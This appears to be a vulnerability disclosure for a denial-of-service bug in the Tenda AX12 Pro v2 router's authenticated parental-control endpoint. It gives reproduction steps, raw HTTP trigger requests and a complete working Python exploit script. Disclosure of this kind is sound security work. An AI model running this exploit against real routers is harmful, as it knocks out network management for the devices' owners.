# Tenda AX12 Pro v2 - Denial of Service via Oversized parentControlList[0].allowDateList[0].accessDate Value

### Information

Vendor: Tenda

Affected Product: AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router)

Affected Firmware Version: V16.03.49.44_cn (hardware version V2.0)

Vendor Homepage: https://www.tenda.com.cn/

Vendor Contact Information: Product Security Incident Response Team (PSIRT): productsecure@tenda.cn (PGP supported; official Product Security Advisory page: https://old.tendacn.com/page/securityadvisory)

![Vendor contact information](images/00_vendor_contact.png)

Affected Component: Authenticated HTTP management service (TCP/80), POST /;stok=<token>/goform/setModules?modules=parentControlList

### Description

Tenda AX12 Pro v2 router firmware V16.03.49.44_cn (hardware version V2.0) contains an improper input validation vulnerability in the authenticated HTTP management interface for the parentControlList configuration module. Insufficient validation of oversized values supplied to the parentControlList[0].allowDateList[0].accessDate parameter in setModules requests disrupts the HTTP management service. An authenticated attacker with access to the web management interface can exploit this issue to cause a denial of service, and repeated requests may result in sustained service unavailability.

### Exploit Demo

**Prerequisites**
- Target: Tenda AX12 Pro v2, hardware version V2.0, firmware V16.03.49.44_cn, with the authenticated HTTP management service reachable on TCP/80.
- Valid administrator credentials for the web management interface.
- Direct network access to the web management interface for the PoC and the MSG requests.
- A power-cycle method to restore a known-good state after each trigger (and physical access to the WPS/RESET button where the trigger causes persistent failure).

**Device identification**

![Tenda AX12 Pro v2 device label](images/01_device_label.jpg)

The device label identifies the Tenda AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router, hardware version V2.0). Serial numbers, MAC addresses, and configuration secrets are pixelated.

![Tenda AX12 Pro v2 firmware and hardware version](images/02_firmware_version.png)

The router web interface reports software version V16.03.49.44_cn and hardware version V2.0.

**Confirmed trigger surface**

| # | Trigger point | Confirmed values | Confirmed impact |
|---|---|---|---|
| 1 | `POST /;stok=<token>/goform/setModules?modules=parentControlList`, `parentControlList[0].allowDateList[0].accessDate` | 512 literal `A` characters (canonical, reproduced 3/3); 580 `A` characters; 208-character non-ASCII string; 2048 `1` characters; 3970-character repeating non-ASCII string | Connection closed without HTTP response; HTTP management unavailable for several seconds and then recovered after power cycle. |

The issue was identified by authenticated HTTP fuzzing of `setModules` and confirmed by controlled single-parameter replay and manual reproduction. Every listed value reproduced the outage in the base evaluation.

**Screenshot evidence map:** Variant 1 (oversized `parentControlList[0].allowDateList[0].accessDate`) → [03_poc_terminal_case1.png](images/03_poc_terminal_case1.png).

**Reproduction procedure**
1. Authenticate to the router management interface with `POST /login/Auth` and retain the returned `stok`, `sign`, and session cookie.
2. Send the `parentControlList` request with `parentControlList[0].allowDateList[0].accessDate` set to 512 literal `A` characters (see MSG and PoC).
3. Observe that the connection closes without an HTTP response and that subsequent management requests fail or are temporarily unavailable.
4. Power-cycle the router to restore a known-good state.

**Verification and controls**
- Canonical value: 512 `A` characters reproduced in 3/3 controlled runs; all five retained values (512 `A`, 580 `A`, 208-character non-ASCII, 2048 `1`, and 3970-character repeating non-ASCII) produced the outage.
- Attribution: each tested value changed only `parentControlList[0].allowDateList[0].accessDate`; all other fields remained at baseline values.
- Negative single-parameter checks on the same module did not reproduce for `accessEn`, `accessTime`, `deviceList[0].hostname`, `deviceList[0].mac`, `deviceList[0].manufacturer`, `groupName`, `urlEn`, `urlFilterMode`, or `urlList[0]`.
- Baseline requests returned normal HTTP responses and health checks; a power cycle restored service after every run.

**Manual reproduction evidence**

The capture and output excerpt below are from the actual human-run reproduction documented for this report; no screenshot or log content is synthesized. Local shell paths, private addresses, and session tokens are redacted.

**Variant 1 — Oversized `parentControlList[0].allowDateList[0].accessDate`**

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/4] Logged in; received session token and AES signing key
[2/4] Checking pre-trigger health...
[Health] before trigger: HTTP 302 (reachable)
[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=parentControlList with an oversized accessDate value (512 characters) (839 UTF-8 bytes) <<<
[3/4] Trigger request ended with ConnectionError after 21.86 s
[Health] +1 s after trigger: ConnectionError (unavailable)
[Health] +5 s after trigger: HTTP 302 (reachable)
[Health] +10 s after trigger: HTTP 302 (reachable)
[Health] +15 s after trigger: HTTP 302 (reachable)
```

![Manual reproduction terminal output for oversized accessDate](images/03_poc_terminal_case1.png)

*Manual PoC terminal output: the 512-character `accessDate` request ends with `ConnectionError` after 21.86 seconds; the +1 second health check is unavailable and the management interface returns HTTP 302 from +5 seconds onward.*

### POC

The following standalone Python 3 PoC reproduces the representative trigger. It requires `requests` and `pycryptodome`. Replace the placeholder target and credentials at the top of the script before execution.

```python
#!/usr/bin/env python3
"""Tenda AX12 Pro v2 parentControlList accessDate denial-of-service PoC.

Authorized testing only. Replace the placeholder target and credential values before execution.
"""
import base64
import hashlib
import json
import time
import urllib.parse

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

TARGET_IP = "192.0.2.10"  # replace with the authorized router IP
TARGET_PORT = 80
USERNAME = "<USERNAME>"  # replace with the web-management username
PASSWORD = "<PASSWORD>"  # replace with the web-management password
REQUEST_INTERVAL = 1.0
AES_IV = b"EU5H62G9ICGRNI43"
TRIGGER_VALUE = "A" * 512
CLIENT_MAC = "00:00:5E:00:53:01"  # neutral test identifiers; replace if a known client entry is required
CLIENT_HOSTNAME = "test-client-000000000000"
TRIGGER_BODY = json.dumps({
    "parentControlList": [{
        "groupName": "111",
        "urlEn": True,
        "urlFilterMode": "forbid",
        "controlEn": True,
        "deviceList": [{"mac": CLIENT_MAC, "hostname": CLIENT_HOSTNAME, "manufacturer": "unknown"}],
        "allowDateList": [{"accessTime": "06:00-22:00", "accessDate": TRIGGER_VALUE, "accessEn": False}],
        "urlList": ["www.baidu.com"],
        "timeEn": False,
    }],
}, ensure_ascii=False, separators=(",", ":"))


def login():
    session = requests.Session()
    payload = json.dumps({
        "userName": USERNAME,
        "password": hashlib.md5(PASSWORD.encode("utf-8")).hexdigest().upper(),
    }, separators=(",", ":"))
    response = session.post(
        f"http://{TARGET_IP}:{TARGET_PORT}/login/Auth",
        data=payload,
        headers={"Content-Type": "application/json; charset=UTF-8"},
        timeout=5,
    )
    data = response.json()
    if data.get("errCode") not in (0, "0"):
        raise RuntimeError(f"login rejected: errCode={data.get('errCode')}")
    return session, urllib.parse.unquote(str(data["stok"])), str(data["sign"])


def wrap_body(sign, plaintext):
    cipher = AES.new(sign.encode("utf-8"), AES.MODE_CBC, AES_IV)
    encrypted = cipher.encrypt(pad(plaintext.encode("utf-8"), AES.block_size))
    return json.dumps({"data": base64.b64encode(encrypted).decode("ascii")}, separators=(",", ":"))


def health(label):
    try:
        response = requests.get(f"http://{TARGET_IP}:{TARGET_PORT}/", timeout=2, allow_redirects=False)
        reachable = response.status_code in (200, 301, 302, 401, 403)
        print(f"[Health] {label}: HTTP {response.status_code} ({'reachable' if reachable else 'unavailable'})")
        return reachable
    except requests.RequestException as exc:
        print(f"[Health] {label}: {type(exc).__name__} (unavailable)")
        return False


def main():
    print("[1/4] Checking pre-trigger health...")
    health("before trigger")
    session, stok, sign = login()
    print("[2/4] Logged in; received session token and AES signing key")
    time.sleep(REQUEST_INTERVAL)

    plaintext = TRIGGER_BODY
    wire_body = wrap_body(sign, plaintext)
    url = f"http://{TARGET_IP}:{TARGET_PORT}/;stok={stok}/goform/setModules?modules=parentControlList"
    headers = {
        "Connection": "keep-alive",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json; charset=UTF-8",
        "Referer": f"http://{TARGET_IP}/index.html",
    }
    print(f"[3/4] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=parentControlList with oversized parentControlList[0].allowDateList[0].accessDate ({len(TRIGGER_VALUE)} characters; body {len(TRIGGER_BODY.encode('utf-8'))} UTF-8 bytes) <<<")
    started = time.time()
    try:
        response = session.post(url, data=wire_body, headers=headers, timeout=(3.05, 25))
        print(f"[3/4] Response: HTTP {response.status_code}, {len(response.content)} bytes after {time.time() - started:.2f} s")
    except requests.RequestException as exc:
        print(f"[3/4] Trigger request ended with {type(exc).__name__} after {time.time() - started:.2f} s")

    health_start = time.time()
    for delay in (1, 5, 10, 15):
        wait = delay - (time.time() - health_start)
        if wait > 0:
            time.sleep(wait)
        health(f"at +{delay} s after trigger")


if __name__ == "__main__":
    main()
    print("[INFO] If the device is unavailable, power-cycle it before continuing.")
```

### MSG

The placeholder sequences `<STOK>`, `<SIGN>`, `<COOKIE>`, `<USERNAME>`, `<PASSWORD>`, `<TARGET_IP>` replace dynamic or private values. For authenticated POST requests the firmware expects the logical JSON body to be AES-128-CBC/PKCS7 encrypted with the per-session `sign` key and sent as `{"data":"<base64>"}`; the PoC implements this wrapping. Angle-bracket placeholders are not sent literally.

Precondition - authenticate and obtain the session token, sign key, and session cookie (not the trigger):
```http
POST /login/Auth HTTP/1.1
Host: <TARGET_IP>
Content-Type: application/json; charset=UTF-8
Content-Length: <LOGIN_BODY_LENGTH>

{"userName":"<USERNAME>","password":"<UPPERCASE_MD5(PASSWORD)>"}
```

The response is HTTP 200 JSON containing `stok=<STOK>`, `sign=<SIGN>`, and `Set-Cookie: <COOKIE>`.

>>> TRIGGER REQUEST <<<
```http
POST /;stok=<STOK>/goform/setModules?modules=parentControlList HTTP/1.1
Host: <TARGET_IP>
Connection: keep-alive
Content-Length: 1143
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json; charset=UTF-8
Referer: http://<TARGET_IP>/index.html
Cookie: <COOKIE>

{"data":"<BASE64(AES-128-CBC-PKCS7(LOGICAL_BODY, key=<SIGN>, IV=EU5H62G9ICGRNI43))>"}
```

The logical body contains 512 literal `A` characters in `parentControlList[0].allowDateList[0].accessDate` (839 UTF-8 bytes); the client identifiers are neutral test values:
```json
{"parentControlList":[{"groupName":"111","urlEn":true,"urlFilterMode":"forbid","controlEn":true,"deviceList":[{"mac":"00:00:5E:00:53:01","hostname":"test-client-000000000000","manufacturer":"unknown"}],"allowDateList":[{"accessTime":"06:00-22:00","accessDate":"<512 literal A characters>","accessEn":false}],"urlList":["www.baidu.com"],"timeEn":false}]}
```

### Credit

```text
CRFuzzer
```
